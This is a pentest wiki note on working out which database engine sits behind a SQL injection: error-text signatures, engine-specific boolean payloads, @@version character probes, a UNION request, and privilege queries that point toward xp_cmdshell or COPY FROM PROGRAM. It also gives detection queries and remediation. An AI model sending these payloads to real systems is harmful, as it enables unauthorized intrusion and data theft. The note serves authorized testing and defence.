# SQLi DBMS Fingerprinting

Almost every SQL injection payload is engine-specific — the comment marker, the concatenation operator, the delay function and the metadata tables all differ — so identifying whether you are talking to MySQL, PostgreSQL, Microsoft SQL Server, Oracle or SQLite is the step that decides whether the rest of your payloads work at all.

> [!warning] Authorized use only
> The probes below deliberately provoke database errors and read server metadata. Run them only against systems you own or have explicit written authorization to test. Error-provoking probes fill application and database logs, and the concatenation probes in particular will generate a burst of syntax errors that operations teams reasonably treat as an incident.

---

## Overview

Fingerprinting proceeds from cheapest to most invasive, and you should stop as soon as you have a confident answer:

1. **Context inference.** What is the stack? A `.aspx` endpoint behind IIS is overwhelmingly likely to be MSSQL; a WordPress or Laravel application is MySQL/MariaDB; a Django or Rails app is more often PostgreSQL; an embedded appliance or a mobile backend may be SQLite. This is a prior, not evidence — act on it, but confirm it.
2. **Error text.** If any database error reaches you, it usually names the engine outright or carries an unmistakable error-code format.
3. **Syntax differentials.** Send a payload that is valid on exactly one engine and see whether the response changes. This works even with errors fully suppressed, using the boolean oracle from [[SQLi-Blind-Payloads]].
4. **Version functions.** Once the engine is known, read the exact version string — it determines which features (aggregate functions, JSON support, `STRING_AGG`) are available.

Steps 3 and 4 both work blind. Step 3 is the one that matters on a well-configured target.

---

## How It Works

### Why the engine determines the payload

These five engines diverge on nearly every construct an injection payload uses:

| Construct | MySQL / MariaDB | PostgreSQL | MSSQL | Oracle | SQLite |
| --- | --- | --- | --- | --- | --- |
| String concat | `CONCAT('a','b')`, `'a' 'b'` | `'a' \|\| 'b'` | `'a' + 'b'`, `CONCAT()` | `'a' \|\| 'b'`, `CONCAT()` | `'a' \|\| 'b'` |
| `\|\|` means | logical OR (unless `PIPES_AS_CONCAT`) | concat | *(invalid)* | concat | concat |
| Line comment | `-- ` (space required), `#` | `--` | `--` | `--` | `--` |
| Block comment | `/* */`, `/*! */` | `/* */` (nestable) | `/* */` | `/* */` | `/* */` |
| Constant `SELECT` | no `FROM` needed | no `FROM` needed | no `FROM` needed | **`FROM DUAL` required** | no `FROM` needed |
| Row limit | `LIMIT 1 OFFSET 0` | `LIMIT 1 OFFSET 0` | `SELECT TOP 1`, `OFFSET…FETCH` | `ROWNUM<=1`, `FETCH FIRST 1 ROWS ONLY` (12c+) | `LIMIT 1 OFFSET 0` |
| Substring | `SUBSTRING`, `MID` | `substr` | `SUBSTRING` | `SUBSTR` | `substr` |
| Stacked queries | driver-dependent, usually **no** in PHP `mysqli`/PDO | usually yes | **yes** | **no** | yes (`sqlite3_exec`) |
| Metadata | `information_schema` | `information_schema`, `pg_catalog` | `INFORMATION_SCHEMA`, `sys.*` | `all_tables`, `user_tab_columns` | `sqlite_master` |
| Delay | `SLEEP(n)` | `pg_sleep(n)` | `WAITFOR DELAY` | `DBMS_SESSION.SLEEP(n)` | *(none)* |

The `||` row is the single most useful differential in the table, because one payload distinguishes MySQL from everything else. The `FROM DUAL` row is the second, because it isolates Oracle.

### Why `information_schema` is not a fingerprint

`information_schema` exists on MySQL, MariaDB, PostgreSQL and MSSQL (it is an ISO SQL feature), so a successful `SELECT … FROM information_schema.tables` narrows the field but does not identify the engine. Oracle and SQLite do **not** have it, so a *failure* is informative in a way a success is not.

---

## Finding It

### Read the error text

This is the fastest path when errors are visible. Provoke one with a bare quote:

```http
GET /item?id=1%27 HTTP/1.1
Host: target.example
```

**MySQL / MariaDB** — error 1064, and the message names the product:

```text
You have an error in your SQL syntax; check the manual that corresponds to your
MySQL server version for the right syntax to use near ''' at line 1
```

MariaDB substitutes "MariaDB server version" in the same sentence, which is itself a fork fingerprint. Other high-signal MySQL errors:

```text
ERROR 1222 (21000): The used SELECT statements have a different number of columns
ERROR 1054 (42S22): Unknown column 'x' in 'where clause'
Warning: mysqli_fetch_array() expects parameter 1 to be mysqli_result, bool given
```

That last one is a PHP warning rather than a database error, but it is an extremely common tell that a `mysqli_query()` returned `false` — i.e. the query broke — even when the database message itself is suppressed.

**PostgreSQL** — `LINE n:` plus a caret pointing at the offending token, and SQLSTATE codes:

```text
ERROR:  unterminated quoted string at or near "'"
LINE 1: SELECT id, title FROM items WHERE id = 1'
                                               ^
ERROR:  syntax error at or near "UNION"
ERROR:  invalid input syntax for type integer: "1'"
```

The `LINE 1:` / caret pair is essentially unique to PostgreSQL among these five.

**Microsoft SQL Server** — `Msg n, Level n, State n, Line n`, or the ODBC/OLE DB wrapper text:

```text
Msg 105, Level 15, State 1, Line 1
Unclosed quotation mark after the character string ''.

Msg 102, Level 15, State 1, Line 1
Incorrect syntax near '1'.

Msg 205, Level 16, State 1, Line 1
All queries combined using a UNION, INTERSECT or EXCEPT operator must have an
equal number of expressions in their target lists.

Msg 245, Level 16, State 1, Line 1
Conversion failed when converting the varchar value 'admin' to data type int.
```

Msg 245 is the one that makes MSSQL error-based extraction so productive: **the failing value is echoed back in the error**, which is exactly what the `CONVERT(INT,(SELECT …))` payloads in [[SQLi-Union-Payloads]] exploit. On .NET stacks the wrapper is usually `System.Data.SqlClient.SqlException`.

**Oracle** — `ORA-` numeric codes, five digits:

```text
ORA-01756: quoted string not properly terminated
ORA-00933: SQL command not properly ended
ORA-00923: FROM keyword not found where expected
ORA-01789: query block has incorrect number of result columns
ORA-00904: "X": invalid identifier
```

On Java stacks the wrapper is `java.sql.SQLSyntaxErrorException`; on PHP, `oci_execute()` warnings.

**SQLite** — messages from the driver, naming the token:

```text
SQLite3::query(): Unable to prepare statement: 1, unrecognized token: "'"
near "UNION": syntax error
SELECTs to the left and right of UNION do not have the same number of result columns
sqlite3.OperationalError: no such column: x
```

The Python wrapper `sqlite3.OperationalError` and PHP's `SQLite3::query()` are both dead giveaways.

### Syntax differentials for a blind target

When no error text is visible, use the boolean oracle. Each pair below is *true on one engine and a syntax error (therefore false/blocked) elsewhere*. Send it and watch the response.

```sql
-- MySQL vs everything else: does || mean OR or concat?
-- On MySQL, 'a'||'b' is 0 (falsy), so this whole condition is FALSE.
-- On PostgreSQL/Oracle/SQLite, 'a'||'b' is 'ab', so it is TRUE.
1' AND 'a'||'b'='ab'-- 

-- MySQL-only string juxtaposition concatenation
1' AND 'a' 'b'='ab'-- 

-- MySQL-only: # comment, and the @@ system-variable syntax
1' AND @@version IS NOT NULL#

-- MSSQL-only: + as string concatenation, and @@VERSION
1' AND 'a'+'b'='ab'-- 
1' AND LEN('abc')=3--            -- LEN() is MSSQL; LENGTH() is everyone else

-- Oracle-only: FROM DUAL is mandatory for a constant select
1' AND (SELECT 1 FROM DUAL)=1-- 
1' AND ROWNUM=1-- 

-- PostgreSQL-only: :: cast operator and a PostgreSQL-only catalog
1' AND 1::int=1-- 
1' AND (SELECT count(*) FROM pg_catalog.pg_class)>0-- 

-- SQLite-only: sqlite_version() and sqlite_master
1' AND sqlite_version() IS NOT NULL-- 
1' AND (SELECT count(*) FROM sqlite_master)>0-- 
```

Run them in that order and you will usually have the answer in three or four requests. Confirm any positive with a second, independent differential — a single request that happens to match the "true" page is not proof.

The original payload list contains the MSSQL system-catalog probe in the same spirit:

```sql
' and 1 in (select min(name) from sysobjects where xtype = 'U' and name > '.') --
```

`sysobjects` is the legacy MSSQL system table (`sys.objects` is the modern replacement, and `sysobjects` remains as a compatibility view), so this succeeds only on MSSQL. Note that it does double duty: it fingerprints *and* returns the first user table name via the error or the boolean.

### The `@@version` character probes

Moved verbatim from the original payload list, this is character-by-character identification of the version string using a boolean oracle — the `M` branch confirms MySQL and the `M`/`i`/`c`/`S` sequence spells out "Microsoft SQL Server":

```sql
' AND MID(VERSION(),1,1) = '5';
 and (select substring(@@version,1,1))='X'
 and (select substring(@@version,1,1))='M'
 and (select substring(@@version,2,1))='i'
 and (select substring(@@version,2,1))='y'
 and (select substring(@@version,3,1))='c'
 and (select substring(@@version,3,1))='S'
 and (select substring(@@version,3,1))='X'
```

The design is worth unpacking, because it is cleverer than it looks. `@@version` exists on both MySQL and MSSQL, and `SUBSTRING` exists on both, so the *payload* is portable. The first three characters then separate them:

- MySQL 5.x/8.x returns something like `8.0.36-0ubuntu0.22.04.1` — first character is a digit.
- MariaDB returns `10.11.6-MariaDB` or `5.5.5-10.4.32-MariaDB` — also a digit first.
- MSSQL returns `Microsoft SQL Server 2019 (RTM-CU25) …` — `M`, `i`, `c`.

So a `true` on `substring(@@version,1,1)='M'` followed by `='i'` at position 2 and `='c'` at position 3 identifies MSSQL without ever seeing the string. `' AND MID(VERSION(),1,1) = '5';` is the MySQL-only form — `MID()` and `VERSION()` are MySQL/MariaDB — testing for the 5.x major version.

Automate the whole read with binary search rather than equality tests; see the extractor script in [[SQLi-Blind-Payloads]].

---

## Exploitation

### Version and identity functions per engine

Once the engine is known, read its identity. These are the values worth pulling first, because they gate everything else.

**MySQL / MariaDB**

```sql
SELECT VERSION();                    -- '8.4.11-standard'
SELECT @@version, @@version_comment, @@version_compile_os;
SELECT USER(), CURRENT_USER(), DATABASE(), CONNECTION_ID();
SELECT @@hostname, @@datadir, @@secure_file_priv, @@basedir;
SELECT @@sql_mode;                   -- tells you whether PIPES_AS_CONCAT is on
```

`USER()` returns the user *the client asked for*; `CURRENT_USER()` returns the account the server actually authenticated as. They differ when an anonymous account matched, and that difference is itself a finding.

`@@secure_file_priv` decides whether `LOAD_FILE` and `INTO OUTFILE` are usable — see [[Dumping-Data-Injection]].

**PostgreSQL**

```sql
SELECT version();                    -- 'PostgreSQL 16.2 on x86_64-pc-linux-gnu, ...'
SELECT current_setting('server_version_num');   -- '160002'
SELECT current_user, session_user, current_database();
SELECT inet_server_addr(), inet_server_port();
SELECT usesuper FROM pg_user WHERE usename = current_user;
```

`usesuper` is the one that matters: a superuser connection means `COPY … FROM PROGRAM` command execution is available.

**Microsoft SQL Server**

```sql
SELECT @@VERSION;
SELECT SERVERPROPERTY('ProductVersion'), SERVERPROPERTY('Edition'), SERVERPROPERTY('MachineName');
SELECT SYSTEM_USER, USER_NAME(), DB_NAME(), @@SERVERNAME;
SELECT IS_SRVROLEMEMBER('sysadmin');   -- 1 means xp_cmdshell is reachable
```

**Oracle**

```sql
SELECT banner FROM v$version;                      -- needs SELECT on v$version
SELECT version FROM v$instance;
SELECT * FROM product_component_version;           -- more widely readable
SELECT user FROM dual;
SELECT sys_context('USERENV','DB_NAME') FROM dual;
SELECT sys_context('USERENV','SESSION_USER') FROM dual;
```

Prefer `product_component_version` over `v$version` — application accounts frequently lack `SELECT` on the `v$` dynamic performance views but can read the former.

**SQLite**

```sql
SELECT sqlite_version();             -- '3.45.1'
SELECT name FROM sqlite_master WHERE type='table';
PRAGMA database_list;                -- reveals the on-disk file path
```

SQLite has no user concept at all — the "database user" is whatever OS user owns the process. If you have SQLite injection you already have the privileges of the web process against that file, which is why `PRAGMA database_list` (the file path) is more useful than any identity function.

### Fold fingerprinting into the first union

If a union already works, get the engine and identity in one request rather than three:

```http
GET /item?id=-1'%20UNION%20ALL%20SELECT%20NULL,CONCAT_WS(0x3a,VERSION(),USER(),DATABASE()),NULL--%20 HTTP/1.1
Host: target.example
```

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
Content-Length: 942

<h2>8.0.36-0ubuntu0.22.04.1:webapp@10.0.3.14:shopdb</h2>
```

`CONCAT_WS` is MySQL-specific; the PostgreSQL equivalent is `concat_ws`, MSSQL has `CONCAT_WS` from 2017, and Oracle needs nested `||`.

### Distinguishing MySQL from MariaDB

They diverge enough to matter — MariaDB has `/*M! */` comments, different `information_schema` extensions, sequences, and no `CHECK` on `@@version_comment` matching MySQL's.

```sql
SELECT @@version_comment;   -- 'MySQL Community Server - GPL' vs 'mariadb.org binary distribution'
SELECT @@version;           -- MariaDB strings contain the literal 'MariaDB'
SELECT count(*) FROM information_schema.plugins WHERE plugin_name='Aria';  -- >0 on MariaDB
```

MariaDB 5.5.5 through 10.x historically reported `5.5.5-10.x.y-MariaDB` for client-compatibility reasons, so treating the leading `5.5.5` as the real version is a classic mistake.

### Distinguishing MSSQL editions and Azure SQL

```sql
SELECT SERVERPROPERTY('EngineEdition');
-- 1 Personal/Desktop, 2 Standard, 3 Enterprise, 4 Express,
-- 5 Azure SQL Database, 6 Azure Synapse Analytics, 8 Azure SQL Managed Instance
```

This matters because `xp_cmdshell` does not exist on Azure SQL Database (EngineEdition 5), so an otherwise-promising `sysadmin` finding leads nowhere there.

---

## Impact

| Aspect | Detail |
| --- | --- |
| Direct impact | Low on its own — version and user strings are information disclosure, typically Low/Informational in isolation. |
| Enabling impact | High. Fingerprinting is the precondition for every other SQLi technique; a wrong guess wastes the whole engagement's payload budget. |
| Privilege discovery | `IS_SRVROLEMEMBER('sysadmin')`, `usesuper`, `CURRENT_USER()` and `@@secure_file_priv` turn "there is an injection" into "there is remote code execution" or "there is not". |
| Attack-surface disclosure | An exact version string maps directly to known CVEs for that build, and to feature availability (`STRING_AGG`, JSON functions, `FETCH FIRST`). |
| Reporting | Verbose database errors are usually reported as a separate finding (information disclosure / improper error handling) alongside the injection itself. |

---

## Detection

**Error-rate monitoring is the primary control.** Fingerprinting by syntax differential *works by causing syntax errors*. A client that generates a dozen distinct SQL syntax errors in a minute is fingerprinting, and this signal survives every encoding and comment trick in [[SQLi-WAF-Bypass-Payloads]] because the error happens at the parser.

- MySQL: track `Com_stmt_*` failures and the error log; better, use `performance_schema.events_statements_history_long` and alert on rows where `MYSQL_ERRNO` is 1064, 1054 or 1222 originating from the application account.
  ```sql
  SELECT MYSQL_ERRNO, COUNT(*) AS n, LEFT(SQL_TEXT,120) AS sample
  FROM performance_schema.events_statements_history_long
  WHERE MYSQL_ERRNO IN (1064, 1054, 1222)
  GROUP BY MYSQL_ERRNO, sample
  ORDER BY n DESC;
  ```
- PostgreSQL: `log_min_error_statement = error` and alert on SQLSTATE `42601` (syntax error) and `42703` (undefined column) from the application role.
- MSSQL: an Extended Events session on `error_reported` filtered to `severity >= 15` catches Msg 102/105/205/245.
- Oracle: unified auditing on failed statements for the application schema.

Baseline first — a healthy application produces essentially zero SQL syntax errors in steady state, so the threshold can be set very low.

**Version-function reads.** Legitimate application code reads `VERSION()` or `@@VERSION` at most once, at startup. Any occurrence of `version()`, `@@version`, `sqlite_version()`, `banner from v$version` or `SERVERPROPERTY` in a *runtime* query digest is anomalous. Query-digest monitoring (`pg_stat_statements`, MySQL statement digests, MSSQL Query Store) catches this cleanly and is immune to obfuscation because it sees the parsed form.

**Catalog access from the application account.** Alert on any read of `information_schema.tables`, `pg_class`, `sys.objects`, `all_tables` or `sqlite_master` by the web application's database user. ORMs read the catalog at migration time, not on every request, so this should be near-silent in production.

**Error-message egress.** Independently of detecting the attacker, detect the *leak*: scan responses in staging for `ORA-`, `Msg \d+, Level`, `You have an error in your SQL syntax`, `unterminated quoted string` and `unrecognized token`. Any of these reaching a client is a finding in its own right.

```bash
grep -aoE 'ORA-[0-9]{5}|Msg [0-9]+, Level [0-9]+|You have an error in your SQL syntax|unterminated quoted string|SQLite3::|sqlite3\.OperationalError' responses.log | sort | uniq -c
```

---

## Remediation

**Parameterize.** As everywhere in this family, the root fix is that input never reaches the parser as syntax. Fingerprinting probes are only meaningful because the injection exists.

**Suppress database error detail in production — completely.** Generic error pages remove the entire "read the error text" path and force the attacker onto the slower blind differentials. This is one of the rare cases where hiding information is a genuine control rather than obscurity, because the error text has no legitimate consumer outside development.

```php
<?php
// Production settings — errors logged, never rendered.
ini_set('display_errors', '0');
ini_set('log_errors', '1');
ini_set('error_log', '/var/log/php/app-error.log');
error_reporting(E_ALL);

// And make PDO throw rather than emit warnings that leak into output.
$pdo = new PDO($dsn, $user, $pass, [
    PDO::ATTR_ERRMODE => PDO::ERRMODE_EXCEPTION,
]);
```

```python
# Flask — never ship with debug=True; the Werkzeug debugger renders the full
# SQL statement and traceback, and offers an interactive console.
app.run(debug=False)
```

```xml
<!-- ASP.NET — send a generic page to remote clients. -->
<system.web>
  <customErrors mode="On" defaultRedirect="~/Error" />
</system.web>
```

Pair this with the error-rate alerting above, so suppressing the message does not also suppress your own visibility. See [[Debug-and-Error-Leakage]] for the wider treatment of this class.

**Restrict metadata access.** Where the engine allows it, keep the application account out of the catalog:

- PostgreSQL: `REVOKE ALL ON SCHEMA information_schema FROM webapp;` and avoid granting `pg_read_all_stats`.
- MSSQL: deny `VIEW DEFINITION` and `VIEW SERVER STATE` to the application login; `SERVERPROPERTY` reads are harder to block, so rely on least privilege instead.
- Oracle: grant object privileges directly rather than via roles like `SELECT_CATALOG_ROLE`, and do not grant `SELECT` on `v$` views.
- MySQL: `information_schema` visibility is scoped to objects the account has privileges on, so least privilege *is* the metadata control.

**Least privilege, restated for this note specifically.** The values an attacker fingerprints for — `sysadmin`, `usesuper`, `FILE`, `@@secure_file_priv` unset — are all things you can simply not grant. An application account with no superuser rights, no file privileges and access to exactly its own schema turns a critical finding into a serious-but-contained one.

**Do not rely on hiding the version.** Removing the version banner does not remove the version, and the syntax differentials in this note work regardless. Patch the engine.

---

## References

- MySQL 8.4 Reference Manual — [Information Functions](https://dev.mysql.com/doc/refman/8.4/en/information-functions.html) for `VERSION()`, `USER()`, `CURRENT_USER()`, `DATABASE()`, `CONNECTION_ID()`; `USER()` reflects the client-specified account while `CURRENT_USER()` reflects the authenticated one.
- MySQL 8.4 Reference Manual — [Server Error Message Reference](https://dev.mysql.com/doc/mysql-errors/8.4/en/server-error-reference.html) for errors 1064, 1054 and 1222.
- MySQL 8.4 Reference Manual — [Server SQL Modes](https://dev.mysql.com/doc/refman/8.4/en/sql-mode.html) for `PIPES_AS_CONCAT`.
- MariaDB Documentation — [VERSION()](https://mariadb.com/kb/en/version/) and [Comment Syntax](https://mariadb.com/kb/en/comment-syntax/) for the `/*M! */` form.
- PostgreSQL Documentation — [System Information Functions](https://www.postgresql.org/docs/current/functions-info.html) for `version()`, `current_user`, `current_database()`, and [PostgreSQL Error Codes](https://www.postgresql.org/docs/current/errcodes-appendix.html) for SQLSTATE `42601` / `42703`.
- Microsoft Learn — [SERVERPROPERTY (Transact-SQL)](https://learn.microsoft.com/en-us/sql/t-sql/functions/serverproperty-transact-sql) including the `EngineEdition` value list, and [Database Engine Events and Errors](https://learn.microsoft.com/en-us/sql/relational-databases/errors-events/database-engine-events-and-errors) for Msg 102, 105, 205 and 245. Error 205 text: "All queries combined using a UNION, INTERSECT or EXCEPT operator must have an equal number of expressions in their target lists."
- Oracle Database Error Help — [ORA-01789](https://docs.oracle.com/en/error-help/db/ora-01789/): "query block has incorrect number of result columns".
- Oracle Database Reference — [PRODUCT_COMPONENT_VERSION](https://docs.oracle.com/en/database/oracle/oracle-database/19/refrn/PRODUCT_COMPONENT_VERSION.html) and [V$VERSION](https://docs.oracle.com/en/database/oracle/oracle-database/19/refrn/V-VERSION.html).
- SQLite — [Core Functions](https://www.sqlite.org/lang_corefunc.html) for `sqlite_version()`, [The Schema Table](https://www.sqlite.org/schematab.html) for `sqlite_master`, and [PRAGMA statements](https://www.sqlite.org/pragma.html) for `database_list`.
- OWASP Web Security Testing Guide — [WSTG-INFO-02: Fingerprint Web Server](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/01-Information_Gathering/02-Fingerprint_Web_Server) and [WSTG-INPV-05: Testing for SQL Injection](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/05-Testing_for_SQL_Injection).
- sqlmap documentation — [Usage wiki](https://github.com/sqlmapproject/sqlmap/wiki/Usage) describes `-f` / `--fingerprint` and `--banner`, which automate exactly this process. **sqlmap is not installed in this environment**; this is cited from documentation.

---

## Related
- [[SQL-Injection-Payload-List]] — the parent payload hub this note was split out of, and the index to the other three payload notes.
- [[SQLi-Union-Payloads]] — the extraction payloads whose concatenation operator and metadata tables this note tells you how to choose.
- [[SQLi-Blind-Payloads]] — the boolean oracle that makes the syntax differentials here work with no error text at all.
- [[SQLi-WAF-Bypass-Payloads]] — comment syntax and operator availability differ per engine, so fingerprint before choosing an evasion.
- [[Types-of--SQL-Injections(SQLi)]] — the taxonomy that names the techniques these fingerprints select between.
- [[Using-information_schema-for-SQL-Injection]] — what to do once the engine is confirmed as MySQL.
- [[Dumping-Data-Injection]] — `@@secure_file_priv` and the `FILE` privilege, read during fingerprinting, decide whether this path is open.
- [[Debug-and-Error-Leakage]] — the wider treatment of verbose errors reaching clients, which is what makes step 2 of this note trivial.
- [[Error-based-Basic-Injection]] — the guided MySQL lab where these error strings appear in context.
- [[SQL-Injection(SQLi)]] — parent concept note defining the vulnerability class.
